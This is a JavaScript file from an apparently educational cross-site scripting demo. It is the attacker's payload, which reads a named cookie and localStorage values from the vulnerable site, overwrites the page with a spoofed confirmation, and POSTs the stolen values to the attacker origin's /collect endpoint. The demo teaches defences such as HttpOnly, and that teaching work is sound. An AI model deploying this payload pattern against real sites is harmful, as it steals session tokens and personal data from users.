// The attacker's script, served from the survey origin (http://127.0.0.1:<port>/js).
//
// It runs inside the vulnerable site (http://localhost:<port>) because the reflected
// response was interpreted as HTML and its <img onerror> loaded this file. From here
// it has the same access as the site's own scripts.
//
// Educational version: it reads only the demo's synthetic xsspost_ values, by name.
// It never enumerates cookies or storage, so unrelated data in your browser is untouched.
(() => {
  const attackerOrigin = new URL(document.currentScript.src).origin;

  const readCookie = (name) => document.cookie
    .split('; ')
    .find((pair) => pair.startsWith(`${name}=`))
    ?.slice(name.length + 1) ?? null;

  const stolen = {
    xsspost_token: readCookie('xsspost_token'),
    xsspost_employee_name: localStorage.getItem('xsspost_employee_name'),
    xsspost_employee_number: localStorage.getItem('xsspost_employee_number'),
  };

  // 1. Replace the flash of JSON with a convincing confirmation page.
  //    The address bar still shows the vulnerable site.
  document.title = 'Thank you';
  const stylesheet = document.createElement('link');
  stylesheet.rel = 'stylesheet';
  stylesheet.href = `${attackerOrigin}/assets/style.css`;
  document.head.append(stylesheet);
  document.body.innerHTML = `
    <main class="thanks"><h1>Thank you<br>Who's awesome? You're awesome!</h1></main>
    <aside class="demo-notice" aria-labelledby="demo-notice-title">
      <h2 id="demo-notice-title">⚠ Educational demo: what just happened</h2>
      <p>A script from <code>${attackerOrigin}</code> ran inside <code>${location.origin}</code>.
      It looked for the demo's synthetic values:</p>
      <ul id="demo-findings"></ul>
      <p>It sent what it could read to the attacker's server, which printed it in the terminal running
      <code>node servers.js</code>. <a href="${location.origin}/?from=survey#demonstration">Return to the private page</a>
      to see the result and try the protections.</p>
    </aside>`;
  const findings = document.getElementById('demo-findings');
  for (const [name, value] of Object.entries(stolen)) {
    const item = document.createElement('li');
    item.textContent = value === null
      ? `${name}: not readable (missing, or hidden from JavaScript by HttpOnly)`
      : `${name}: read by the script`;
    findings.append(item);
  }

  // 2. Send the values to the attacker's server. no-cors: the attacker does not need to read a reply.
  fetch(`${attackerOrigin}/collect`, { method: 'POST', mode: 'no-cors', body: JSON.stringify(stolen) });
})();
